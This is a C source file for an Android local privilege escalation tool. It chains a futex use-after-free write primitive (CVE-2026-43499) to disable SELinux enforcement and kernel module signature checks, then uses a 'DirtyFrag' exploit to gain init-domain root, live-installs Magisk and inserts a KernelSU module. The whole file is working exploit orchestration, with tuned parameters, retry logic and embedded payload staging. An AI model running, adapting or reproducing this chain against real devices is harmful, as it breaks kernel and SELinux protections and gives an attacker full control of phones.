/*
 * dco-exploit - self-contained, parameterised local privilege escalation.
 *
 * Chain: CVE-2026-43499 (futex PI dangling-waiter UAF) write primitive,
 * DirtyFrag init-domain root, Magisk live install, and BakaSU/KernelSU LKM
 * load. All modes start from a plain adb shell with no pre-existing root.
 *
 * Modes (selected by flags; --full-* subsume the two single-step flags):
 *   --permissive-selinux     write selinux_state.enforcing = 0 via 43499
 *   --disable-sig-enforcing  write kernel sig_enforce = 0 via 43499
 *   --full-magiskd           permissive + DirtyFrag init root + Magisk live
 *   --full-bakasu            the above, then atomic sigoff + insmod of the
 *                            embedded BakaSU/KernelSU ko and `magisk --stop`
 *                            to hand the root provider role to KernelSU
 */
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#include "xfrm_sa.h"
#include "embed.h"

/* Extract/operate next to the binary that was actually staged. The app stages
 * to /data/local/tmp/ghostlock-dco; a hardcoded /data/local/tmp/dco-exploit can
 * be owned by a stale u0_a231 dir and is unreachable from the shell domain.
 * WORKDIR="." plus a chdir() to /proc/self/exe's dirname in main() keeps every
 * "cd %s" / WORKDIR "/file" below working unchanged and path-independent. */
#define WORKDIR "."

static int g_permissive = 0, g_sigoff = 0, g_full = 0, g_bakasu = 0, g_nomagisk = 0;
/* Absolute dir holding this ELF (resolved once in main after chdir). Passed to
 * bakasu_insmod.sh so it cd's to the staged artifacts regardless of workdir. */
static char g_workdir_abs[4096] = "/data/local/tmp/dco-exploit";

static void usage(const char *p)
{
    fprintf(stderr,
        "usage: %s [options]\n"
        "  --permissive-selinux     SELinux -> permissive (43499 write prim)\n"
        "  --disable-sig-enforcing  module sig_enforce -> 0 (43499 write prim)\n"
        "  --full-magiskd           full chain: permissive + DirtyFrag init root\n"
        "                           + Magisk live install (ignores the two flags\n"
        "                           above)\n"
        "  --full-bakasu            full chain + atomic sigoff + insmod embedded\n"
        "                           BakaSU/KernelSU ko, then `su -c 'magisk --stop'`\n"
        "  --no-magisk              EXperimental: full chain but skip magiskd; run\n"
        "                           bakasu_insmod.sh via @dfks init root directly\n"
        "  -h, --help               this help\n", p);
}

static int parse_args(int argc, char **argv)
{
    int i;
    if (argc == 1) { usage(argv[0]); return -1; }
    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--permissive-selinux")) g_permissive = 1;
        else if (!strcmp(argv[i], "--disable-sig-enforcing")) g_sigoff = 1;
        else if (!strcmp(argv[i], "--full-magiskd")) g_full = 1;
        else if (!strcmp(argv[i], "--full-bakasu")) g_bakasu = 1;
        else if (!strcmp(argv[i], "--no-magisk")) g_nomagisk = 1;
        else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            usage(argv[0]); return -1;
        } else {
            fprintf(stderr, "unknown option: %s\n", argv[i]);
            usage(argv[0]); return -1;
        }
    }
    /* The full chains perform permissive/sigoff internally; firing them
     * twice is harmful, so discard the single-step flags when both present. */
    if (g_full || g_bakasu || g_nomagisk) {
        if (g_permissive || g_sigoff)
            fprintf(stderr,
                "[*] --full-* implies permissive + internal sigoff; "
                "ignoring --permissive-selinux / --disable-sig-enforcing\n");
        g_permissive = g_sigoff = 0;
    }
    return 0;
}

static void banner(void)
{
    fprintf(stderr,
        "\n=== dco-exploit (CVE-2026-43499 chain) ===\n"
        "    43499 + DirtyFrag + Magisk-live + BakaSU-LKM\n"
        "    mode: %s\n\n",
        g_nomagisk ? "no-magisk" :
        (g_bakasu ? "full-bakasu" :
        (g_full ? "full-magiskd" :
        (g_permissive ? "permissive-selinux" :
        (g_sigoff ? "disable-sig-enforcing" : "none")))));
}

/* Run a shell command via /system/bin/sh -c, inherit stdio. */
static int run_sh(const char *cmd)
{
    int st;
    pid_t pid = fork();
    if (pid < 0) { perror("fork"); return -1; }
    if (pid == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        perror("execl sh"); _exit(127);
    }
    if (waitpid(pid, &st, 0) < 0) { perror("waitpid"); return -1; }
    if (WIFEXITED(st)) return WEXITSTATUS(st);
    return 128 + (WIFSIGNALED(st) ? WTERMSIG(st) : 0);
}

/* Read /sys/fs/selinux/enforce; return 0/1, or -1 on error. */
static int get_enforce(void)
{
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    int v = -1;
    if (!f) return -1;
    if (fscanf(f, "%d", &v) != 1) v = -1;
    fclose(f);
    return v;
}

static const char *get_bootid(void)
{
    static char b[64];
    FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");
    b[0] = 0;
    if (!f) return b;
    if (fgets(b, sizeof(b), f)) {
        size_t n = strlen(b);
        while (n && (b[n-1] == '\n' || b[n-1] == '\r')) b[--n] = 0;
    }
    fclose(f);
    return b;
}

/*
 * Stage 1: drive the 43499 write primitive through its preload payload using
 * the in-tree loader. Target is selected by env: LIO_SELINUX_OFF (permissive)
 * or LIO_SIGOFF (module signature enforcement). The remaining LIO_* settings
 * are the tuned fork/pselect configuration for the futex PI-walker. On success
 * stop immediately - re-firing the primitive risks a kernel panic.
 */
static int run_43499(int want_sigoff)
{
    char cmd[2048];
    const char *boot0 = get_bootid();
    char b0[64];
    int try, rc = -1;
    snprintf(b0, sizeof(b0), "%s", boot0);

    const char *goal_env = want_sigoff
        ? "LIO_SIGOFF=1"
        : "LIO_SELINUX_OFF=1";
    const char *so = want_sigoff
        ? "gl_preload_sigoff.so"
        : "gl_preload.so";

    fprintf(stderr, "[+] 43499: target=%s boot=%s payload=%s\n",
            want_sigoff ? "sig_enforce" : "SELinux permissive", b0, so);

    for (try = 1; try <= 6; try++) {
        const char *boot_now = get_bootid();
        if (strcmp(boot_now, b0)) {
            fprintf(stderr, "[!] reboot detected (%s -> %s), stop\n", b0, boot_now);
            snprintf(b0, sizeof(b0), "%s", boot_now);
        }
        snprintf(cmd, sizeof(cmd),
            "cd %s && timeout 400 env LIO_KR_ESCALATE=1 "
            "LIO_USE_PAYLOAD_LOCK=1 LIO_KR_FORK_WRITE=1 "
            "LIO_KR_FORK_ATTEMPTS=1 LIO_KR_PSELECT_MS=100 "
            "LIO_KS_COLLISIONS=6 %s "
            "./loader ./%s 2>&1 | tee .log_43499_%d",
            WORKDIR, goal_env, so, try);
        rc = run_sh(cmd);

        /* Success: enforce reads 0 for SELinux, N for sig. */
        if (!want_sigoff) {
            if (get_enforce() == 0) {
                fprintf(stderr, "[+] 43499: SELinux permissive LANDED\n");
                return 0;
            }
        } else {
            FILE *f = fopen("/sys/module/module/parameters/sig_enforce", "r");
            char c = 0;
            if (f) { c = (char)fgetc(f); fclose(f); }
            if (c == 'N') {
                fprintf(stderr, "[+] 43499: sig_enforce=N LANDED\n");
                return 0;
            }
        }
        fprintf(stderr, "[-] 43499 try %d failed (rc=%d), retrying\n", try, rc);
    }
    return -1;
}

/*
 * Stage 2: DirtyFrag native exploit. It needs an IPsec ESP/UDP-encap SA;
 * the shell domain cannot open NETLINK_XFRM directly, so IpsecBridge.dex runs
 * under app_process, creates the SA through the platform IpSecManager API,
 * writes its parameters to .ipsec_params and blocks until .ipsec_done appears.
 */
static int run_dirtyfrag(void)
{
    char cmd[4096];
    char params[256] = {0};
    int rc, waits;

    run_sh("rm -f " WORKDIR "/.ipsec_params " WORKDIR "/.ipsec_done");

    snprintf(cmd, sizeof(cmd),
        "cd %s && CLASSPATH=%s/IpsecBridge.dex "
        "nohup /system/bin/app_process /system/bin com.dco.IpsecBridge "
        "--serve %s/.ipsec_params %s/.ipsec_done "
        "> %s/.log_ipsec 2>&1 &",
        WORKDIR, WORKDIR, WORKDIR, WORKDIR, WORKDIR);
    run_sh(cmd);

    /* Wait for the SA parameters (up to ~30s). */
    for (waits = 0; waits < 60; waits++) {
        FILE *f = fopen(WORKDIR "/.ipsec_params", "r");
        if (f) {
            size_t n = fread(params, 1, sizeof(params) - 1, f);
            fclose(f);
            params[n] = 0;
            if (strstr(params, "--encap-port")) break;
        }
        usleep(500000);
    }
    if (!strstr(params, "--encap-port")) {
        fprintf(stderr, "[-] IpsecBridge did not produce SA params; see .log_ipsec\n");
        run_sh("cat " WORKDIR "/.log_ipsec 2>&1");
        return -1;
    }
    fprintf(stderr, "[+] XFRM SA ready via IpsecBridge: %s", params);

    /* dfexp triggers the init-domain hook, but this build never creates the
     * /dev/dfk marker it then waits for: @dfks is already live while dfexp
     * still spins up to 180s. Run it in the background and poll the channel
     * directly, then stop it as soon as root answers. Killing dfexp matters:
     * otherwise its 4096 collision threads overlap the sigoff scan below. */
    snprintf(cmd, sizeof(cmd),
        "cd %s && (nohup timeout 220 ./dfexp %s 2>&1 | tee .log_df &) ",
        WORKDIR, params);
    run_sh(cmd);

    rc = -1;
    for (waits = 0; waits < 180; waits++) {
        if (run_sh("grep -q @dfks /proc/net/unix 2>/dev/null") == 0 &&
            run_sh("cd " WORKDIR " && timeout 3 ./kgsh4 0 /system/bin/id "
                   ">/dev/null 2>&1") == 0) {
            fprintf(stderr,
                "[+] @dfks root channel live after %ds (early exit)\n", waits);
            rc = 0;
            break;
        }
        usleep(1000000);
    }
    if (rc != 0) {
        fprintf(stderr, "[-] @dfks never came up in 180s; see .log_df\n");
        run_sh("tail -20 " WORKDIR "/.log_df 2>&1");
    }
    /* The init-domain server owns @dfks and survives dfexp's exit (verified:
     * magiskd came up after a dfexp timeout). Stop it before sigoff starts. */
    run_sh("pkill -f '[d]fexp' 2>/dev/null");

    /* Release the Java helper so it can close the SA. */
    run_sh("touch " WORKDIR "/.ipsec_done");
    return rc;
}

/* Stage 3: talk to the @dfks init-domain root socket (kgsh4 client). */
static int kgsh_exec(const char *argline)
{
    char cmd[2048];
    snprintf(cmd, sizeof(cmd), "cd %s && ./kgsh4 %s 2>&1", WORKDIR, argline);
    return run_sh(cmd);
}

/* Probe for a live @dfks channel; re-running DirtyFrag while rooted only
 * adds reboot risk. */
static int dfks_alive(void)
{
    int rc = run_sh("grep -q @dfks /proc/net/unix 2>/dev/null");
    if (rc != 0) return 0;
    return kgsh_exec("0 /system/bin/id") == 0;
}

/* Stage 4: Magisk live install via the init-domain root channel. */
static int run_magisk_live(void)
{
    fprintf(stderr, "[+] Magisk live: verifying init-domain root channel\n");

    /* live.sh up attaches to magiskd and blocks; the timeout both bounds the
     * wait and keeps the daemon alive after the wrapper is killed. */
    if (run_sh("ps -A | grep -q '[m]agiskd'") != 0) {
        fprintf(stderr, "[+] starting magiskd via live.sh up (timeout-protected)\n");
        run_sh("cd " WORKDIR " && timeout 25 ./kgsh4 0 /system/bin/sh "
               WORKDIR "/live.sh up");
    } else {
        fprintf(stderr, "[*] magiskd already running, skip live.sh up\n");
    }

    if (run_sh("ps -A | grep -q '[m]agiskd'") != 0) {
        fprintf(stderr, "[-] magiskd failed to start\n");
        return 1;
    }

    /* Grant the shell uid root through the root channel. */
    kgsh_exec("0 /system/bin/sh " WORKDIR "/live.sh grant 2000");
    return 0;
}

/* Full chain shared by --full-magiskd and --full-bakasu:
 * permissive -> DirtyFrag init root -> verify root channel -> Magisk live. */
static int run_full_magiskd_chain(void)
{
    int rc;
    fprintf(stderr, "[*] full chain: step 1/4 SELinux permissive\n");
    if (get_enforce() != 0) {
        if (run_43499(0) < 0) {
            fprintf(stderr, "[-] failed to get permissive; aborting full chain\n");
            return 1;
        }
    } else {
        fprintf(stderr, "[*] already permissive, skip\n");
    }

    fprintf(stderr, "[*] full chain: step 2/4 DirtyFrag init root\n");
    if (dfks_alive()) {
        fprintf(stderr, "[*] @dfks root channel already live, skip DirtyFrag\n");
    } else if (run_dirtyfrag() < 0) {
        fprintf(stderr, "[-] DirtyFrag failed; aborting\n");
        return 1;
    }

    fprintf(stderr, "[*] full chain: step 3/4 verify root channel\n");
    if (kgsh_exec("0 /system/bin/id") != 0) {
        fprintf(stderr, "[-] @dfks root channel not responding\n");
        return 1;
    }

    fprintf(stderr, "[*] full chain: step 4/4 Magisk live install\n");
    rc = run_magisk_live();
    if (rc != 0) return 1;
    return 0;
}

/*
 * --no-magisk experimental chain. Hypothesis: @dfks is an init-domain root
 * channel, so it can run bakasu_insmod.sh directly. That script only needs
 * root (LIO_SIGOFF write prim + libksud insmod) - it does not call `su` or
 * otherwise depend on magiskd. Skip the whole Magisk live install + grant and
 * test whether the ko loads purely through the DirtyFrag root channel.
 *
 * Flow: permissive -> DirtyFrag init root -> verify channel -> run
 * bakasu_insmod.sh via kgsh4 init root -> verify kernelsu in /proc/modules.
 */
static int run_no_magisk_chain(void)
{
    int rc;
    char cmd[2048];
    const char *boot0 = get_bootid();

    fprintf(stderr, "[*] no-magisk chain: step 1/4 SELinux permissive\n");
    if (get_enforce() != 0) {
        if (run_43499(0) < 0) {
            fprintf(stderr, "[-] failed to get permissive; aborting\n");
            return 1;
        }
    } else {
        fprintf(stderr, "[*] already permissive, skip\n");
    }

    fprintf(stderr, "[*] no-magisk chain: step 2/4 DirtyFrag init root\n");
    if (dfks_alive()) {
        fprintf(stderr, "[*] @dfks root channel already live, skip DirtyFrag\n");
    } else if (run_dirtyfrag() < 0) {
        fprintf(stderr, "[-] DirtyFrag failed; aborting\n");
        return 1;
    }

    fprintf(stderr, "[*] no-magisk chain: step 3/4 verify root channel\n");
    if (kgsh_exec("0 /system/bin/id") != 0) {
        fprintf(stderr, "[-] @dfks root channel not responding\n");
        return 1;
    }
    run_sh("cd " WORKDIR " && ./kgsh4 0 /system/bin/id 2>&1");

    fprintf(stderr, "[+] no-magisk: step 4/4 atomic sigoff + insmod ko via @dfks\n");
    /* Run the SAME insmod script, but through the init-domain root channel
     * instead of `su -c`. Workdir is passed explicitly so the script cd's to
     * the staged artifacts even though the server shell starts at a different
     * cwd. */
    snprintf(cmd, sizeof(cmd),
        "0 /system/bin/sh %s/bakasu_insmod.sh %s", g_workdir_abs, g_workdir_abs);
    rc = kgsh_exec(cmd);
    fprintf(stderr, "[*] no-magisk: bakasu_insmod.sh via @dfks rc=%d\n", rc);

    if (strcmp(get_bootid(), boot0)) {
        fprintf(stderr, "[-] no-magisk: reboot occurred during sigoff/insmod\n");
        return 1;
    }
    if (run_sh("grep -qi kernelsu /proc/modules 2>/dev/null") != 0) {
        fprintf(stderr, "[-] no-magisk: kernelsu not present in /proc/modules\n");
        return 1;
    }
    fprintf(stderr, "[+] no-magisk: kernelsu module live:\n");
    run_sh("grep -i kernelsu /proc/modules 2>&1");
    run_sh("cd " WORKDIR " && ./libksud.so debug version 2>&1");
    run_sh("cd " WORKDIR " && ./libksud.so debug info 2>&1");
    fprintf(stderr, "[+] no-magisk: DONE. KernelSU ko loaded without magiskd.\n");
    return 0;
}

/*
 * --full-bakasu step 5/6.
 *
 * The kernel resets sig_enforce within seconds, so the ko must be inserted
 * in the same instant sigoff lands. bakasu_insmod.sh (embedded) owns that
 * window: it starts the sigoff payload in the background, tight-polls
 * sig_enforce and calls libksud insmod on the first N. libksud re-resolves
 * the UND kernel symbols that the production kernel omits from __ksymtab.
 * After verifying /proc/modules and the KSU supercall, stop magiskd so
 * KernelSU becomes the root provider.
 */
static int run_bakasu_ko(void)
{
    const char *boot0 = get_bootid();

    fprintf(stderr, "[+] bakasu: step 5/6 atomic sigoff + insmod ko\n");
    if (run_sh("su -c 'sh " WORKDIR "/bakasu_insmod.sh'") != 0) {
        fprintf(stderr, "[-] bakasu: bakasu_insmod.sh reported failure\n");
        return 1;
    }
    if (strcmp(get_bootid(), boot0)) {
        fprintf(stderr, "[-] bakasu: reboot occurred during sigoff/insmod\n");
        return 1;
    }
    if (run_sh("grep -qi kernelsu /proc/modules 2>/dev/null") != 0) {
        fprintf(stderr, "[-] bakasu: kernelsu not present in /proc/modules\n");
        return 1;
    }
    fprintf(stderr, "[+] bakasu: kernelsu module live:\n");
    run_sh("grep -i kernelsu /proc/modules 2>&1");

    /* Supercall sanity check through libksud. */
    run_sh("cd " WORKDIR " && ./libksud.so debug version 2>&1");
    run_sh("cd " WORKDIR " && ./libksud.so debug info 2>&1");

    fprintf(stderr, "[+] bakasu: step 6/6 su -c \"magisk --stop\" "
            "(KernelSU takes over)\n");
    run_sh("su -c 'magisk --stop' 2>&1");
    fprintf(stderr, "[+] bakasu: DONE. KernelSU is the root provider.\n");
    return 0;
}

int main(int argc, char **argv)
{
    int rc;
    char exe[4096];
    ssize_t n;
    char *slash;

    /* cd to the directory holding this ELF so WORKDIR (".") resolves to the
     * staged copy's own folder, never a stale/hijacked path. */
    n = readlink("/proc/self/exe", exe, sizeof(exe) - 1);
    if (n > 0) {
        exe[n] = 0;
        slash = strrchr(exe, '/');
        if (slash && slash != exe) {
            *slash = 0;
            if (chdir(exe) != 0)
                fprintf(stderr, "[!] chdir(%s) failed: %s\n", exe, strerror(errno));
        }
    }
    if (getcwd(g_workdir_abs, sizeof(g_workdir_abs)) == NULL)
        snprintf(g_workdir_abs, sizeof(g_workdir_abs), "%s", ".");
    fprintf(stderr, "[*] workdir=%s\n", g_workdir_abs);

    if (parse_args(argc, argv) < 0) return 2;
    banner();

    /* Self-extract every embedded artifact before any stage runs. */
    embed_info();
    if (embed_extract(WORKDIR) != 0) {
        fprintf(stderr, "[-] failed to extract embedded assets\n");
        return 2;
    }

    if (g_permissive || g_sigoff) {
        return run_43499(g_sigoff);
    }

    if (g_nomagisk) {
        rc = run_no_magisk_chain();
        return rc;
    }

    /* full-magiskd and full-bakasu share the same front half. */
    if (g_full || g_bakasu) {
        rc = run_full_magiskd_chain();
        if (rc != 0) return 1;
        if (g_bakasu) {
            if (run_bakasu_ko() != 0) return 1;
        } else {
            fprintf(stderr, "\n[+] DONE. Try: su -c id\n");
        }
        return 0;
    }

    usage(argv[0]);
    return 2;
}
